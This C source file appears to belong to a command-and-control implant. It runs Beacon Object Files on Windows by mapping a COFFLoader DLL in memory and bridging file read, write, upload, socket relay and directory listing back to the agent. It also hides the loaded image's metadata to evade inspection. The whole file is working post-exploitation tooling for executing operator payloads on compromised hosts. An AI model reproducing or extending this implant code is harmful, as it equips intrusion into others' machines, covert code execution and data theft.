/*
 * bof.c — Windows BOF execution through the COFFLoader DLL.
 *
 * The loader is a dependency image mapped by image.c, not a build-time import.
 * Its LoadAndRun export takes a single Beacon-style buffer:
 *
 *   uint32(skip) | CString(entry, padded to 4) | blob(coff) | blob(args)
 *
 * Argument packing itself is shared core code (src/core/bof_args.c), so a BOF
 * receives the same token format on both platforms.
 */

#define WIN32_LEAN_AND_MEAN

#include "bof.h"

#include "host_bridge.h"
#include "platform.h"

#include <limits.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#define C2_BOF_OUTPUT_MAX (64u * 1024u * 1024u)

typedef int(C2_HOST_CDECL *load_and_run_fn)(char *buffer, uint32_t size,
                                            int(C2_HOST_CDECL *callback)(char *,
                                                                         int));
typedef const char *(C2_HOST_CDECL *last_error_fn)(void);

typedef struct {
  const c2_bof_host *host;
} win_bof_host_ctx;

static const c2_bof_host *win_host_of(void *vctx) {
  const win_bof_host_ctx *ctx = (const win_bof_host_ctx *)vctx;
  return ctx != NULL ? ctx->host : NULL;
}

static int win_host_read(void *vctx, const char *path, unsigned char **out,
                         unsigned long *len, char *err, int err_cap) {
  const c2_bof_host *host = win_host_of(vctx);
  if (host == NULL || host->read == NULL) {
    host_bridge_set_error(err, err_cap, "ReadFile unavailable");
    return C2_ERR_UNSUPPORTED;
  }
  if (out == NULL || len == NULL) {
    host_bridge_set_error(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  *out = NULL;
  *len = 0;
  uint8_t *buf = NULL;
  size_t n = 0;
  int rc = host->read(host->ctx, path, &buf, &n, err, err_cap);
  if (rc != 0) {
    free(buf);
    return rc;
  }
  if (n > (size_t)ULONG_MAX) {
    free(buf);
    host_bridge_set_error(err, err_cap, "file too large");
    return C2_ERR_OVERFLOW;
  }
  *out = (unsigned char *)buf;
  *len = (unsigned long)n;
  return C2_OK;
}

static int win_host_write(void *vctx, const char *path,
                          const unsigned char *data, unsigned long len,
                          char *err, int err_cap) {
  const c2_bof_host *host = win_host_of(vctx);
  if (host == NULL || host->write == NULL) {
    host_bridge_set_error(err, err_cap, "WriteFile unavailable");
    return C2_ERR_UNSUPPORTED;
  }
  return host->write(host->ctx, path, data, (size_t)len, err, err_cap);
}

static int win_host_upload(void *vctx, const char *token, const char *path,
                           unsigned long offset, char *err, int err_cap) {
  const c2_bof_host *host = win_host_of(vctx);
  if (host == NULL || host->upload == NULL) {
    host_bridge_set_error(err, err_cap, "UploadFile unavailable");
    return C2_ERR_UNSUPPORTED;
  }
  return host->upload(host->ctx, token, path, offset, err, err_cap);
}

static int win_host_sha256(void *vctx, const unsigned char *data,
                           unsigned long len, char *hex, unsigned long hex_cap,
                           char *err, int err_cap) {
  const c2_bof_host *host = win_host_of(vctx);
  if (host == NULL || host->sha256 == NULL) {
    host_bridge_set_error(err, err_cap, "Sha256Hex unavailable");
    return C2_ERR_UNSUPPORTED;
  }
  return host->sha256(host->ctx, data, (size_t)len, hex, (size_t)hex_cap, err,
                      err_cap);
}

static int win_host_relay(void *vctx, const char *token, int fd,
                          int idle_seconds, char *err, int err_cap) {
  const c2_bof_host *host = win_host_of(vctx);
  if (host == NULL || host->relay == NULL) {
    host_bridge_set_error(err, err_cap, "RelaySocket unavailable");
    return C2_ERR_UNSUPPORTED;
  }
  return host->relay(host->ctx, token, fd, idle_seconds, err, err_cap);
}

static int win_host_list(void *vctx, const char *path, host_list_cb cb,
                         void *cbctx, char *err, int err_cap) {
  const c2_bof_host *host = win_host_of(vctx);
  if (host == NULL || host->list == NULL) {
    host_bridge_set_error(err, err_cap, "ListDir unavailable");
    return C2_ERR_UNSUPPORTED;
  }
  if (cb == NULL) {
    host_bridge_set_error(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  return host->list(host->ctx, path, cb, cbctx, err, err_cap);
}

static void win_host_release(void *vctx, void *ptr) {
  const c2_bof_host *host = win_host_of(vctx);
  if (ptr != NULL && host != NULL && host->release != NULL)
    host->release(host->ctx, ptr);
}

/* LoadAndRun's callback has no user data, and a BOF runs synchronously on the
 * agent's main thread. One accumulator is therefore enough. */
static uint8_t *g_output;
static size_t g_output_len;
static size_t g_output_cap;
static int g_output_overflow;
static int g_output_oom;

static int C2_HOST_CDECL collect_output(char *data, int size) {
  if (data == NULL || size <= 0)
    return 0;
  size_t n = (size_t)size;
  if (n > C2_BOF_OUTPUT_MAX - g_output_len) {
    g_output_overflow = 1;
    return 0;
  }
  if (g_output_len + n + 1 > g_output_cap) {
    size_t need = g_output_len + n + 1;
    size_t cap = g_output_cap != 0 ? g_output_cap : 4096;
    while (cap < need) {
      if (cap > (C2_BOF_OUTPUT_MAX + 1) / 2) {
        cap = C2_BOF_OUTPUT_MAX + 1;
        break;
      }
      cap *= 2;
    }
    if (cap < need) {
      g_output_oom = 1;
      return 0;
    }
    uint8_t *p = (uint8_t *)realloc(g_output, cap);
    if (p == NULL) {
      g_output_oom = 1;
      return 0;
    }
    g_output = p;
    g_output_cap = cap;
  }
  memcpy(g_output + g_output_len, data, n);
  g_output_len += n;
  g_output[g_output_len] = '\0';
  return 0;
}

static void put_u32(uint8_t **p, uint32_t v) {
  (*p)[0] = (uint8_t)v;
  (*p)[1] = (uint8_t)(v >> 8);
  (*p)[2] = (uint8_t)(v >> 16);
  (*p)[3] = (uint8_t)(v >> 24);
  *p += 4;
}

static void put_blob(uint8_t **p, const uint8_t *data, size_t len) {
  put_u32(p, (uint32_t)len);
  if (len != 0) {
    memcpy(*p, data, len);
    *p += len;
  }
}

/* Every failure returns the text to the caller with its length, so the agent
 * can show the loader error instead of an empty "bof: " banner. */
static c2_status bof_fail(c2_status status, char **out, size_t *out_len,
                          const char *message) {
  *out = c2_strdup(message != NULL && message[0] != '\0' ? message
                                                         : "module failed");
  if (out_len != NULL)
    *out_len = *out != NULL ? strlen(*out) : 0;
  return status;
}

c2_status c2_bof_run_len(const uint8_t *loader_dll, size_t loader_len,
                         const uint8_t *bof, size_t bof_len,
                         const char *export_name, const uint8_t *args,
                         size_t args_len, const c2_bof_host *host, char **out,
                         size_t *out_len) {
  if (loader_dll == NULL || loader_len == 0 || bof == NULL || bof_len == 0 ||
      out == NULL)
    return C2_ERR_ARG;
  *out = NULL;
  if (out_len != NULL)
    *out_len = 0;
  if (args_len > 0 && args == NULL)
    return C2_ERR_ARG;
  if (bof_len > UINT32_MAX || args_len > UINT32_MAX)
    return C2_ERR_OVERFLOW;

  const char *entry =
      (export_name != NULL && export_name[0] != '\0') ? export_name : "go";
  size_t entry_strlen = strlen(entry);
  if (entry_strlen >= UINT32_MAX - 4u)
    return C2_ERR_OVERFLOW;
  size_t entry_raw = entry_strlen + 1;
  size_t entry_len = (entry_raw + 3u) & ~(size_t)3u;
  if (entry_len > UINT32_MAX - 4u || entry_len > SIZE_MAX - 8)
    return C2_ERR_OVERFLOW;

  /* An empty argument list still travels as a length-prefixed empty blob. */
  static const uint8_t empty_args[4] = {0, 0, 0, 0};
  if (args_len == 0) {
    args = empty_args;
    args_len = sizeof(empty_args);
  }

  size_t total = 8 + entry_len;
  if (total > SIZE_MAX - 4 || bof_len > SIZE_MAX - total - 4)
    return C2_ERR_OVERFLOW;
  total += 4 + bof_len;
  if (total > SIZE_MAX - 4 || args_len > SIZE_MAX - total - 4)
    return C2_ERR_OVERFLOW;
  total += 4 + args_len;
  if (total > UINT32_MAX)
    return C2_ERR_OVERFLOW;
  uint8_t *buf = (uint8_t *)calloc(1, total);
  if (buf == NULL)
    return C2_ERR_NOMEM;
  uint8_t *p = buf;
  put_u32(&p, 0);
  put_u32(&p, (uint32_t)entry_len);
  memcpy(p, entry, entry_raw);
  p += entry_len;
  put_blob(&p, bof, bof_len);
  put_blob(&p, args, args_len);

  char err[160];
  c2_module *mod = c2_module_map(loader_dll, loader_len, err, sizeof(err));
  if (mod == NULL) {
    free(buf);
    return bof_fail(C2_ERR_IO, out, out_len,
                    err[0] != '\0' ? err : "loader image rejected");
  }
  load_and_run_fn run = (load_and_run_fn)c2_module_sym(mod, "LoadAndRun");
  last_error_fn last_err = (last_error_fn)c2_module_sym(mod, "LastErrorSymbol");
  if (run == NULL) {
    c2_module_free(mod);
    free(buf);
    return C2_ERR_UNSUPPORTED;
  }

  host_set_bridge_fn set_host =
      (host_set_bridge_fn)c2_module_sym(mod, "SetHostBridge");
  win_bof_host_ctx bridge_ctx = {host};
  if (set_host != NULL) {
    if (host != NULL)
      set_host(&bridge_ctx, win_host_read, win_host_write, win_host_upload,
               win_host_sha256, win_host_relay, win_host_list,
               win_host_release);
    else
      set_host(NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
  }

  /* Exports are resolved; hide the on-disk image metadata before the loader
   * runs. Its code and data are unaffected. */
  c2_module_hide(mod);

  g_output_len = 0;
  g_output_overflow = 0;
  g_output_oom = 0;
  int rc = run((char *)buf, (uint32_t)total, collect_output);
  /* LastErrorSymbol points into the loader image: copy it before unmapping. */
  char error[256];
  error[0] = '\0';
  if (rc != 0 && last_err != NULL) {
    const char *message = last_err();
    if (message != NULL && message[0] != '\0')
      snprintf(error, sizeof(error), "%s", message);
  }
  /* Drop the stack-local bridge_ctx pointer before releasing the loader. */
  if (set_host != NULL)
    set_host(NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
  c2_module_free(mod);
  free(buf);

  char *copy;
  if (g_output != NULL) {
    copy = (char *)malloc(g_output_len + 1);
    if (copy != NULL) {
      memcpy(copy, g_output, g_output_len);
      copy[g_output_len] = '\0';
    }
    free(g_output);
    g_output = NULL;
    g_output_cap = 0;
  } else {
    copy = c2_strdup("");
  }

  if (rc != 0) {
    free(copy);
    char msg[sizeof(error) + 32];
    snprintf(msg, sizeof(msg), "module loader rc=%d: %s", rc,
             error[0] != '\0' ? error : "no error text");
    g_output_len = 0;
    return bof_fail(C2_ERR_PROTO, out, out_len, msg);
  }
  if (g_output_oom) {
    free(copy);
    g_output_len = 0;
    return C2_ERR_NOMEM;
  }
  if (copy == NULL) {
    g_output_len = 0;
    return C2_ERR_NOMEM;
  }
  if (g_output_overflow) {
    free(copy);
    g_output_len = 0;
    return bof_fail(C2_ERR_OVERFLOW, out, out_len,
                    "module output limit exceeded");
  }
  if (out_len != NULL)
    *out_len = g_output_len;
  g_output_len = 0;
  *out = copy;
  return C2_OK;
}

c2_status c2_bof_run(const uint8_t *loader_dll, size_t loader_len,
                     const uint8_t *bof, size_t bof_len,
                     const char *export_name, const uint8_t *args,
                     size_t args_len, const c2_bof_host *host, char **out) {
  return c2_bof_run_len(loader_dll, loader_len, bof, bof_len, export_name, args,
                        args_len, host, out, NULL);
}
